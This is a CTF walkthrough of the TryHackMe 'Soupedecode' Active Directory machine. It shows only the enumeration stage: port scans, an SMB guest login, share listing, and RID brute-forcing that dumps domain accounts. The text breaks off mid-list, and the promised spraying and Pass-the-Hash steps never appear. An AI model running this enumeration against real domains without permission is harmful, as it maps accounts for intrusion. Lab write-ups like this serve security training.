---
title: 'THM Soupedecode: Windows AD Machine Writeup'
description: 'THM Soupedecode Windows AD writeup: enumeration, password spray, user.txt, Pass-the-Hash, GetUserSPNs, cracked service account hashes, backup share and evil-winrm to root.'
date: 2025-10-26
last_modified_at: 2025-10-26
categories:
- Walkthroughs
tags:
- thm
- walkthrough
- windows-ad
- active-directory
- kerberos
- smb
- password-spray
- pass-the-hash
- impacket
- easy
author: Nab6eel
layout: post
image: /assets/img/posts/thm-soupedecode/cover.png
target_type: Machine
os: Windows AD
difficulty: Easy
---

Easy/Windows

### Description

Soupedecode is an intense and engaging challenge in which players must compromise a domain controller by exploiting Kerberos authentication, navigating through SMB shares, performing password spraying, and utilizing Pass-the-Hash techniques. Prepare to test your skills and strategies in this multifaceted cyber security adventure.

---

---

# Enumeration

## Rustscan

```txt
rustscan -a 10.201.15.38 -- -T4 -sVC
```

```txt
Open 10.201.15.38:53
Open 10.201.15.38:88
Open 10.201.15.38:135
Open 10.201.15.38:139
Open 10.201.15.38:389
Open 10.201.15.38:445
Open 10.201.15.38:464
Open 10.201.15.38:593
Open 10.201.15.38:636
Open 10.201.15.38:3269
Open 10.201.15.38:3268
Open 10.201.15.38:3389
Open 10.201.15.38:9389
Open 10.201.15.38:49669
Open 10.201.15.38:49664
Open 10.201.15.38:49673
Open 10.201.15.38:49715
Open 10.201.15.38:49812

```

## Nmap

```txt
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 124 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 124 Microsoft Windows Kerberos (server time: 2025-10-26 18:30:06Z)
135/tcp   open  msrpc         syn-ack ttl 124 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 124 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 124 Microsoft Windows Active Directory LDAP (Domain: SOUPEDECODE.LOCAL0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 124
464/tcp   open  kpasswd5?     syn-ack ttl 124
593/tcp   open  ncacn_http    syn-ack ttl 124 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 124
3268/tcp  open  ldap          syn-ack ttl 124 Microsoft Windows Active Directory LDAP (Domain: SOUPEDECODE.LOCAL0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 124
3389/tcp  open  ms-wbt-server syn-ack ttl 124 Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC01.SOUPEDECODE.LOCAL
| Issuer: commonName=DC01.SOUPEDECODE.LOCAL
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-06-17T21:35:42
| Not valid after:  2025-12-17T21:35:42
| MD5:   8660:d3bc:0e75:671b:8ffd:9a7e:fafb:60b5
| SHA-1: 4349:710e:63b9:e96c:4a8a:c557:c8c4:d217:482f:3673
| -----BEGIN CERTIFICATE-----
| MIIC8DCCAdigAwIBAgIQbquejXfqJohC9UQLVBR+cTANBgkqhkiG9w0BAQsFADAh
| MR8wHQYDVQQDExZEQzAxLlNPVVBFREVDT0RFLkxPQ0FMMB4XDTI1MDYxNzIxMzU0
| MloXDTI1MTIxNzIxMzU0MlowITEfMB0GA1UEAxMWREMwMS5TT1VQRURFQ09ERS5M
| T0NBTDCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBALRjne/Ks+HtZcXt
| BKKUbbTDbTX3AFH72vg8qzFVfmpzCuY6E+nBFUSb7yiQmziAIEWziiRzxh8I6FJ0
| tP3WMdPv1aATe4tAqw9BmlZZu+vcNAMv2ERBAIrWU51dYGBXIuIv/RORbRpvlhdZ
| 9KANtId+bAzFxO/1cl3jrMX512gn1uzz8OrZWH+Bjps6OaZ9qTpu/VWmJTkQIJgM
| LlvMEczaoGzudpCl6i5F3cnGRVU9Lk+sdapL2ILgaZ49EipSj64iUZBi63LyqTJV
| WS81kKzlwg1MS32jFtBRn2e8WPR1NCrB2d6OHGJyCfAlI9C0ViauKHiv6rEMm8tv
| M2pIrNUCAwEAAaMkMCIwEwYDVR0lBAwwCgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQw
| MA0GCSqGSIb3DQEBCwUAA4IBAQAnVIHgBDAr9dDRiG4z8D4k2cF+YprxBcWpuvJc
| UvLNF71bezDuD0NwQxJcLV4ocnI/xCakLzG/VUNatbb3QAY0Bv6G3Rpi9Qytrafe
| rED0pe9DsYadx07ci9/FFCI3dq9AhNqLhk+0Z4xOobvhJFkyX1KxGUBp0qnxhw6t
| a0yNa8q4QX1DMNBa3L61VwFEKdHEho02YJ1rH3r/GUXNGhr9dWO5iMOrXmqtucQv
| x0M7qS02MAv3FEEHUk8gb+MlbQHNZmTpuLTJCThgBy1gxxEJ6ovTar8W/topGCKS
| 3JApQpPFWqxW+yWoahcYkGr9q1SKRX1GIq2mXN3NY8A9Rg36
|_-----END CERTIFICATE-----
| rdp-ntlm-info: 
|   Target_Name: SOUPEDECODE
|   NetBIOS_Domain_Name: SOUPEDECODE
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: SOUPEDECODE.LOCAL
|   DNS_Computer_Name: DC01.SOUPEDECODE.LOCAL
|   DNS_Tree_Name: SOUPEDECODE.LOCAL
|   Product_Version: 10.0.20348
|_  System_Time: 2025-10-26T18:31:05+00:00
|_ssl-date: 2025-10-26T18:31:50+00:00; -6h36m34s from scanner time.
9389/tcp  open  mc-nmf        syn-ack ttl 124 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 124 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 124 Microsoft Windows RPC
49673/tcp open  ncacn_http    syn-ack ttl 124 Microsoft Windows RPC over HTTP 1.0
49715/tcp open  msrpc         syn-ack ttl 124 Microsoft Windows RPC
49812/tcp open  msrpc         syn-ack ttl 124 Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2025-10-26T18:31:07
|_  start_date: N/A
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 34377/tcp): CLEAN (Timeout)
|   Check 2 (port 15291/tcp): CLEAN (Timeout)
|   Check 3 (port 47980/udp): CLEAN (Timeout)
|   Check 4 (port 14014/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: -6h36m37s, deviation: 2s, median: -6h36m38s

```

## SMB

```txt
┌──(kali㉿kali)-[~/thm/soupedecode]
└─$ nxc smb 10.201.15.38 -u 'guest' -p ''
SMB         10.201.15.38    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False) 
SMB         10.201.15.38    445    DC01             [+] SOUPEDECODE.LOCAL\guest: 
```

### Shares

```txt
┌──(kali㉿kali)-[~/thm/soupedecode]
└─$ nxc smb 10.201.15.38 -u 'guest' -p '' --shares
SMB         10.201.15.38    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False) 
SMB         10.201.15.38    445    DC01             [+] SOUPEDECODE.LOCAL\guest: 
SMB         10.201.15.38    445    DC01             [*] Enumerated shares
SMB         10.201.15.38    445    DC01             Share           Permissions     Remark
SMB         10.201.15.38    445    DC01             -----           -----------     ------
SMB         10.201.15.38    445    DC01             ADMIN$                          Remote Admin
SMB         10.201.15.38    445    DC01             backup                          
SMB         10.201.15.38    445    DC01             C$                              Default share
SMB         10.201.15.38    445    DC01             IPC$            READ            Remote IPC
SMB         10.201.15.38    445    DC01             NETLOGON                        Logon server share 
SMB         10.201.15.38    445    DC01             SYSVOL                          Logon server share 
SMB         10.201.15.38    445    DC01             Users                           

```

### Users —rid-brute

```txt
┌──(kali㉿kali)-[~/thm/soupedecode]
└─$ nxc smb 10.201.15.38 -u 'guest' -p '' --rid-brute
SMB         10.201.15.38    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False) 
SMB         10.201.15.38    445    DC01             [+] SOUPEDECODE.LOCAL\guest: 
SMB         10.201.15.38    445    DC01             498: SOUPEDECODE\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         10.201.15.38    445    DC01             500: SOUPEDECODE\Administrator (SidTypeUser)
SMB         10.201.15.38    445    DC01             501: SOUPEDECODE\Guest (SidTypeUser)
SMB         10.201.15.38    445    DC01             502: SOUPEDECODE\krbtgt (SidTypeUser)
SMB         10.201.15.38    445    DC01             512: SOUPEDECODE\Domain Admins (SidTypeGroup)
SMB         10.201.15.38    445    DC01             513: SOUPEDECODE\Domain Users (SidTypeGroup)
SMB         10.201.15.38    445    DC01             514: SOUPEDECODE\Domain Guests (SidTypeGroup)
SMB         10.201.15.38    445    DC01             515: SOUPEDECODE\Domain Computers (SidTypeGroup)
SMB         10.201.15.38    445    DC01             516: SOUPEDECODE\Domain Controllers (SidTypeGroup)
SMB         10.201.15.38    445    DC01             517: SOUPEDECODE\Cert Publishers (SidTypeAlias)
SMB         10.201.15.38    445    DC01             518: SOUPEDECODE\Schema Admins (SidTypeGroup)
SMB         10.201.15.38    445    DC01             519: SOUPEDECODE\Enterprise Admins (SidTypeGroup)
SMB         10.201.15.38    445    DC01             520: SOUPEDECODE\Group Policy Creator Owners (SidTypeGroup)
SMB         10.201.15.38    445    DC01             521: SOUPEDECODE\Read-only Domain Controllers (SidTypeGroup)
SMB         10.201.15.38    445    DC01             522: SOUPEDECODE\Cloneable Domain Controllers (SidTypeGroup)
SMB         10.201.15.38    445    DC01             525: SOUPEDECODE\Protected Users (SidTypeGroup)
SMB         10.201.15.38    445    DC01             526: SOUPEDECODE\Key Admins (SidTypeGroup)
SMB         10.201.15.38    445    DC01             527: SOUPEDECODE\Enterprise Key Admins (SidTypeGroup)
SMB         10.201.15.38    445    DC01             553: SOUPEDECODE\RAS and IAS Servers (SidTypeAlias)
SMB         10.201.15.38    445    DC01             571: SOUPEDECODE\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         10.201.15.38    445    DC01             572: SOUPEDECODE\Denied RODC Password Replication Group (SidTypeAlias)
SMB         10.201.15.38    445    DC01             1000: SOUPEDECODE\DC01$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             1101: SOUPEDECODE\DnsAdmins (SidTypeAlias)
SMB         10.201.15.38    445    DC01             1102: SOUPEDECODE\DnsUpdateProxy (SidTypeGroup)
SMB         10.201.15.38    445    DC01             1103: SOUPEDECODE\bmark0 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1104: SOUPEDECODE\otara1 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1105: SOUPEDECODE\kleo2 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1106: SOUPEDECODE\eyara3 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1107: SOUPEDECODE\pquinn4 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1108: SOUPEDECODE\jharper5 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1109: SOUPEDECODE\bxenia6 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1110: SOUPEDECODE\gmona7 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1111: SOUPEDECODE\oaaron8 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1112: SOUPEDECODE\pleo9 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1113: SOUPEDECODE\evictor10 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1114: SOUPEDECODE\wreed11 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1115: SOUPEDECODE\bgavin12 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1116: SOUPEDECODE\ndelia13 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1117: SOUPEDECODE\akevin14 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1118: SOUPEDECODE\kxenia15 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1119: SOUPEDECODE\ycody16 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1120: SOUPEDECODE\qnora17 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1121: SOUPEDECODE\dyvonne18 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1122: SOUPEDECODE\qxenia19 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1123: SOUPEDECODE\rreed20 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1124: SOUPEDECODE\icody21 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1125: SOUPEDECODE\ftom22 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1126: SOUPEDECODE\ijake23 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1127: SOUPEDECODE\rpenny24 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1128: SOUPEDECODE\jiris25 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1129: SOUPEDECODE\colivia26 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1130: SOUPEDECODE\pyvonne27 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1131: SOUPEDECODE\zfrank28 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1132: SOUPEDECODE\ybob317 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1133: SOUPEDECODE\file_svc (SidTypeUser)
SMB         10.201.15.38    445    DC01             1134: SOUPEDECODE\charlie (SidTypeUser)
SMB         10.201.15.38    445    DC01             1135: SOUPEDECODE\qethan32 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1136: SOUPEDECODE\khenry33 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1137: SOUPEDECODE\sjudy34 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1138: SOUPEDECODE\rrachel35 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1139: SOUPEDECODE\caiden36 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1140: SOUPEDECODE\xbella37 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1141: SOUPEDECODE\smark38 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1142: SOUPEDECODE\zximena448 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1143: SOUPEDECODE\fmike40 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1144: SOUPEDECODE\yeli41 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1145: SOUPEDECODE\knina42 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1146: SOUPEDECODE\vhelen43 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1147: SOUPEDECODE\xoliver44 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1148: SOUPEDECODE\jxander45 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1149: SOUPEDECODE\czane46 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1150: SOUPEDECODE\rwendy47 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1151: SOUPEDECODE\usean48 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1152: SOUPEDECODE\fhenry49 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1153: SOUPEDECODE\xkaren50 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1154: SOUPEDECODE\rbianca51 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1155: SOUPEDECODE\mmona52 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1156: SOUPEDECODE\znora53 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1157: SOUPEDECODE\zlila54 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1158: SOUPEDECODE\lliam55 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1159: SOUPEDECODE\znathan56 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1160: SOUPEDECODE\kbella57 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1161: SOUPEDECODE\malice58 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1162: SOUPEDECODE\gadam59 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1163: SOUPEDECODE\byara60 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1164: SOUPEDECODE\fpenny61 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1165: SOUPEDECODE\tmona62 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1166: SOUPEDECODE\iuma63 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1167: SOUPEDECODE\voscar64 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1168: SOUPEDECODE\mpeter65 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1169: SOUPEDECODE\suna66 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1170: SOUPEDECODE\bmegan67 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1171: SOUPEDECODE\vsteve68 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1172: SOUPEDECODE\zcolin69 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1173: SOUPEDECODE\wzane70 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1174: SOUPEDECODE\poscar71 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1175: SOUPEDECODE\walice72 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1176: SOUPEDECODE\gvera73 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1177: SOUPEDECODE\khenry74 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1178: SOUPEDECODE\otom75 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1179: SOUPEDECODE\hyusuf76 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1180: SOUPEDECODE\xyara77 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1181: SOUPEDECODE\aian78 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1182: SOUPEDECODE\xkate578 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1183: SOUPEDECODE\ctina80 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1184: SOUPEDECODE\xrose81 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1185: SOUPEDECODE\xharper82 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1186: SOUPEDECODE\xkevin83 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1187: SOUPEDECODE\talice84 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1188: SOUPEDECODE\lyvonne85 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1189: SOUPEDECODE\tdelia86 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1190: SOUPEDECODE\dximena87 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1191: SOUPEDECODE\htara88 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1192: SOUPEDECODE\wquinn89 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1193: SOUPEDECODE\agrace90 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1194: SOUPEDECODE\oquinton91 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1195: SOUPEDECODE\reva92 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1196: SOUPEDECODE\hadam93 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1197: SOUPEDECODE\pwyatt94 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1198: SOUPEDECODE\uisaac95 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1199: SOUPEDECODE\msean96 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1200: SOUPEDECODE\lvera97 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1201: SOUPEDECODE\vmark98 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1202: SOUPEDECODE\bvictor99 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1203: SOUPEDECODE\bviolet100 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1204: SOUPEDECODE\qethan101 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1205: SOUPEDECODE\ckevin102 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1206: SOUPEDECODE\qximena103 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1207: SOUPEDECODE\ibella104 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1208: SOUPEDECODE\ywendy105 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1209: SOUPEDECODE\kbob106 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1210: SOUPEDECODE\cuna107 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1211: SOUPEDECODE\stara108 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1212: SOUPEDECODE\jeva109 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1213: SOUPEDECODE\rbob110 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1214: SOUPEDECODE\qyvonne111 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1215: SOUPEDECODE\euna112 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1216: SOUPEDECODE\wmark113 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1217: SOUPEDECODE\nlila114 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1218: SOUPEDECODE\clila115 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1219: SOUPEDECODE\ofaith116 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1220: SOUPEDECODE\mkylie117 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1221: SOUPEDECODE\fbeth103 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1222: SOUPEDECODE\hquinn119 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1223: SOUPEDECODE\nhannah120 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1224: SOUPEDECODE\iuna121 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1225: SOUPEDECODE\xcolin122 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1226: SOUPEDECODE\ckate123 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1227: SOUPEDECODE\lwillow124 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1228: SOUPEDECODE\ngavin125 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1229: SOUPEDECODE\yjack126 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1230: SOUPEDECODE\rnathan127 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1231: SOUPEDECODE\vsean128 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1232: SOUPEDECODE\jtina129 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1233: SOUPEDECODE\wcharlie130 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1234: SOUPEDECODE\isean131 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1235: SOUPEDECODE\yzara132 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1236: SOUPEDECODE\dlila133 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1237: SOUPEDECODE\bnoah134 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1238: SOUPEDECODE\calice135 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1239: SOUPEDECODE\tjohn136 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1240: SOUPEDECODE\zgavin137 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1241: SOUPEDECODE\bkaren138 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1242: SOUPEDECODE\zsophie139 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1243: SOUPEDECODE\hkate140 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1244: SOUPEDECODE\kkaren141 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1245: SOUPEDECODE\rzane142 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1246: SOUPEDECODE\coliver143 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1247: SOUPEDECODE\lviolet144 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1248: SOUPEDECODE\whannah145 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1249: SOUPEDECODE\etara146 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1250: SOUPEDECODE\brachel147 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1251: SOUPEDECODE\inina148 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1252: SOUPEDECODE\wnathan149 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1253: SOUPEDECODE\vopal150 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1254: SOUPEDECODE\vadam151 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1255: SOUPEDECODE\exenia152 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1256: SOUPEDECODE\pkylie153 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1257: SOUPEDECODE\tcody154 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1258: SOUPEDECODE\yleo155 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1259: SOUPEDECODE\tdavid156 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1260: SOUPEDECODE\jdaisy157 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1261: SOUPEDECODE\emegan158 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1262: SOUPEDECODE\bkylie159 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1263: SOUPEDECODE\udaisy160 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1264: SOUPEDECODE\givy161 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1265: SOUPEDECODE\upaula162 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1266: SOUPEDECODE\jliam163 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1267: SOUPEDECODE\ssophie164 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1268: SOUPEDECODE\usteve165 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1269: SOUPEDECODE\eyusuf166 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1270: SOUPEDECODE\gursula167 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1271: SOUPEDECODE\dyara168 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1272: SOUPEDECODE\msam169 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1273: SOUPEDECODE\tkate170 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1274: SOUPEDECODE\pjake171 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1275: SOUPEDECODE\vgeorge172 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1276: SOUPEDECODE\hbianca173 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1277: SOUPEDECODE\yrita174 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1278: SOUPEDECODE\bnina175 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1279: SOUPEDECODE\vyusuf176 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1280: SOUPEDECODE\qquincy177 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1281: SOUPEDECODE\gian178 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1282: SOUPEDECODE\hwillow179 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1283: SOUPEDECODE\sursula180 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1284: SOUPEDECODE\qyara181 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1285: SOUPEDECODE\xhelen182 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1286: SOUPEDECODE\asteve183 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1287: SOUPEDECODE\odiana184 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1288: SOUPEDECODE\dquinn185 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1289: SOUPEDECODE\krose186 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1290: SOUPEDECODE\eliam187 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1291: SOUPEDECODE\hdiana188 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1292: SOUPEDECODE\jmike189 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1293: SOUPEDECODE\jpeter190 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1294: SOUPEDECODE\yzach191 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1295: SOUPEDECODE\enora192 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1296: SOUPEDECODE\bolivia193 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1297: SOUPEDECODE\knathan194 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1298: SOUPEDECODE\kyvonne195 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1299: SOUPEDECODE\rdavid196 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1300: SOUPEDECODE\julysses197 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1301: SOUPEDECODE\vmark198 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1302: SOUPEDECODE\hwyatt199 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1303: SOUPEDECODE\areed200 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1304: SOUPEDECODE\bian201 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1305: SOUPEDECODE\tsophie202 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1306: SOUPEDECODE\ouna203 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1307: SOUPEDECODE\jsean204 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1308: SOUPEDECODE\speter205 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1309: SOUPEDECODE\rtom206 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1310: SOUPEDECODE\dulysses207 (SidTypeUser)
